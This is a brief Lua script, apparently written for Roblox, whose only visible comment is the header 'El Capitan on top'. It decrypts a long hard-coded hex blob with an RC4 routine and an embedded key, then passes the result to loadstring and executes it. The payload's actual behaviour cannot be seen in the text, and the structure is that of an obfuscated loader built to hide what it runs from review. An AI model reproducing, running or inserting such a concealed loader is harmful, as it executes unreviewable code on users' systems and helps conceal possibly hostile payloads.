--[[ ⚓ El Capitan on top ]]
local k="4248bd75266294391f281b87ea842233c3a6157fd6f69de8b02a3379e3021c57"
local d="ff1b67adfce8d8853eb13dc1f612314c7dd8c7d256df08294f07c002ab614cc7522e0f813aa0846a5452bd6a9995683d33a07dbd81bdfbbca09e57c857e5a66dd960206498440e51e2b1f4df62c060724503c2baf8191d9e7a58acd5669fe3a748629e5cf3f13a0a09011a5e2e19fe8f9a3e599d77ce59293afbed03b7a922e88850baf90902ee503d06a012d5edd3af26c8bca97c0e7e60c5232b0b12c5ed17b7001447f681a2e559186904e7d6fdb1fed267812e3507cc6ba412a818c1c425f516a808afd6f04b243cabc4fd5d33f8398260a49575088d4d80230496cb53128e79d15c28570772f9ceb6aae9832d8730ed33049ae9a00e139c2feef8d32acdb8872ab807ade9ce418ef74cbc7ac0722dfb7c7df641ec703d63f95081c53eb6bbe73417a4a1a10eac31b40ccead96686d97ca0ff61532cd795e91b0a7e5ac8c814ee8e5948419c9973fca85205a53403c967ad57d8b39ea69c56516e5c4fd0f82b5dd7de306d66f5d26b31da16b3631d4fab7d08cff370ec7c88c205de578a1df3767d66c737034d896b9ef9632be5070d74801f9406b3fe9242b9d91bda46bd78b5619c177c8dafbbe2f6d2772ee834b081a5883c286f165d7f690a46b5ce19d088f83f976a88413ece436698ca88d7f595701b0f63261a333763eb70de4a2a483b0d2eead8509c366c193234e5731b7f3b31fb07a3bbdc619fa23a705fe67d75d0fb69817e38c29d894b54df065c97726c1ae0ef4be9a86f39a641a98bd5bef06e0a7bd9a2c998c26f8beda8a2b62c9ada71c0c2c6258757411b9a4e8b847a4ec2430f8749fd397"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
